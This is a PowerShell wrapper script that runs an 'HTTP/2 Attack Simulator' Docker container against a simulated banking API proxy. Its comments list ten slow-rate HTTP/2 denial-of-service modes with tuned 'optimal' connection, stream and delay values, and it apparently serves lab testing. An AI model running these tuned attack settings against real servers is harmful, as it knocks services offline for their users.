# PowerShell helper script to run the attacker container
#
# Available attack modes:
#   - normal: Single request (for testing)
#   - slow_body: Slow body transmission (optimal: 200-250 conns, 1-2 streams, 1-2s delay)
#   - idle_stream: Idle stream attack (optimal: 240 conns, 15-20 streams, 5MB body)
#   - delayed_finish: Delayed finish (optimal: 200-250 conns, 1 stream, 5MB body)
#   - slow_headers: Slow HEADERS drip (optimal: 150-200 conns, 2-5s delay)
#   - header_table_abuse: HPACK abuse (optimal: 100-150 conns, 10-20 streams)
#   - zombie_streams: Max concurrent streams (optimal: 200 conns, 50-100 streams)
#   - window_starvation: Window starvation (optimal: 200-250 conns)
#   - tiny_window: Tiny window oscillation (optimal: 150-200 conns, 0.1-0.5s delay)
#   - mixed_low_slow: Combined attack (optimal: 200 conns, 15 streams, 1s delay)
#
# Usage: .\docker-run.ps1 [mode] [host] [port] [conns] [path] [method] [streams] [body_size] [chunk_size] [delay]
# Example: .\docker-run.ps1 idle_stream api-proxy 443 240 /auth/login POST 20 5242880 1024 1

$NETWORK = "sim_net"
# Source IP must be in the sim_net subnet (172.21.0.0/24)
# Use an IP that's not already assigned (check with: docker network inspect sim_net)
# Recommended: Use 172.21.0.100 or higher to avoid conflicts
$SOURCE_IP = "172.21.0.98"
$IMAGE = "http2-attacker"

# Default parameters
# Parameter order: mode host port conns path method streams body_size chunk_size delay
$MODE = if ($args[0]) { $args[0] } else { "idle_stream" }
# Use Docker service name or IP. api-proxy is the service name in Virtual-Bank docker-compose
# Port 443 is the container port (444 is the host mapping)
$TARGET_HOST = if ($args[1]) { $args[1] } else { "api-proxy" }
$PORT = if ($args[2]) { $args[2] } else { "443" }
$CONNS = if ($args[3]) { $args[3] } else { "240" }  # Optimal for most attacks against 250-connection limit
$TARGET_PATH = if ($args[4]) { $args[4] } else { "/auth/login" }
$METHOD = if ($args[5]) { $args[5] } else { "POST" }
$STREAMS = if ($args[6]) { $args[6] } else { "20" }  # Good for idle_stream, zombie_streams
$BODY_SIZE = if ($args[7]) { $args[7] } else { "5242880" }  # 5MB default
$CHUNK_SIZE = if ($args[8]) { $args[8] } else { "1024" }  # 1KB chunks
$DELAY = if ($args[9]) { $args[9] } else { "1" }  # 1 second delay

Write-Host "========================================" -ForegroundColor Cyan
Write-Host "HTTP/2 Attack Simulator" -ForegroundColor Cyan
Write-Host "========================================" -ForegroundColor Cyan
Write-Host "Mode: $MODE" -ForegroundColor Yellow
Write-Host "Method: $METHOD" -ForegroundColor Yellow
Write-Host "Target: ${TARGET_HOST}:${PORT}${TARGET_PATH}" -ForegroundColor Yellow
Write-Host "Connections: $CONNS" -ForegroundColor Green
Write-Host "Streams per connection: $STREAMS" -ForegroundColor Green
Write-Host "Body size: $BODY_SIZE bytes ($([math]::Round($BODY_SIZE/1MB, 2)) MB)" -ForegroundColor Green
Write-Host "Chunk size: $CHUNK_SIZE bytes" -ForegroundColor Green
Write-Host "Delay: $DELAY seconds" -ForegroundColor Green
Write-Host "Source IP: $SOURCE_IP" -ForegroundColor Magenta
Write-Host "========================================" -ForegroundColor Cyan
Write-Host ""

docker run --rm `
  --network "$NETWORK" `
  --ip "$SOURCE_IP" `
  "$IMAGE" python /app/http2_client.py `
  --host "$TARGET_HOST" `
  --port "$PORT" `
  --path "$TARGET_PATH" `
  --method "$METHOD" `
  --mode "$MODE" `
  --conns "$CONNS" `
  --streams "$STREAMS" `
  --body_size "$BODY_SIZE" `
  --chunk_size "$CHUNK_SIZE" `
  --delay "$DELAY" `
  --source_ip "$SOURCE_IP"

